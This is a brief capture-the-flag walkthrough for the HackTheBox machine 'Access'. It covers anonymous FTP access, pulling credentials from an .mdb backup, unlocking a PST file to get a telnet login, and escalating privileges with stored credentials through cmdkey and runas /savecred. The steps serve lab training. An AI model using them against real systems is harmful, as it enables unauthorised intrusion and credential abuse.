Use machine Access on HackTheBox

### Gaining access

![[Pasted image 20250504002259.png]]

- http port is open so goto browser and search for ip
- ftp port is also open
- ftp ip
- anonymous:anonymous login
- ls
- binary
- cd backups
- ls
- get backup.mdb
- cd ..
- cd engineer
- ls
- get "Access Control.zip"
- mdb-sql and readpst are tools which can be used to open and view such files
- after  opening backup.mdb you can see auth_user table and there you see usernames and passwords 
- copy engineer's password
- extract the zip
- pst file is password protected use this password which we recieved now
- load the file in outlook and you can view that now
- you get password for "security" account
- telnet -l security ip
- paste password
- we got a shell

## Escalation

- cmdkey /;os
- this checks if we can use cmdkey or not
- cmdkey /list
- we can see that it has stored credentials for administrator and domain
- C:\Windows\System32\runas.exe /user:ACCESS\Administrator /savecred "C:\Windows\System32\cmd.exe /c TYPE C:\Users\Administrator\Desktop\root.txt > C:\Users\security\root.txt"
- dir
- we can see root.txt
- TYPE root.txt
- 